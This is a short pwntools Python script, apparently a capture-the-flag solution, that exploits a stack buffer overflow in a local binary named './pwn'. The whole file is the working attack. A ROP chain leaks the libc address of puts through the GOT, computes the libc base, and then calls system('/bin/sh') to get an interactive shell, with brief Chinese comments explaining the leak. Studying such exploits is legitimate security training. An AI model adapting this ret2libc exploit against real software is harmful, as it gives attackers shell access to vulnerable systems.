#!/usr/bin/env python3
from pwn import *

context (os='linux',arch='amd64',log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
p = process('./pwn')
elf=ELF("./pwn")
libc=ELF('./libc-2.31.so')
def debug(x=''):
    gdb.attach(p,x)
    pause()

offset=40
puts_got=elf.got['puts']
puts_plt=elf.plt['puts']
# main=elf.plt['main']
main=0x00400698
pop_rdi_ret=0x400753    
payload=b'A'*offset+p64(pop_rdi_ret)+p64(puts_got)+p64(puts_plt)+p64(main)
# puts_got是参数,而puts_plt是用来调用puts函数的。
# 首次调用之后，puts_got即更改为put函数的真实地址。
# 然后，puts_got又恰好被输出了！
p.sendline(payload)
p.recvuntil(b'See you!\n')
putsaddr=u64(p.recv(6).ljust(8,b'\x00'))

libcbase=putsaddr-libc.symbols['puts']
system=libcbase+libc.symbols['system']
binsh=libcbase+next(libc.search(b'/bin/sh'))

payload=b'A'*offset+p64(pop_rdi_ret)+p64(binsh)+p64(system)
p.sendline(payload)

p.interactive()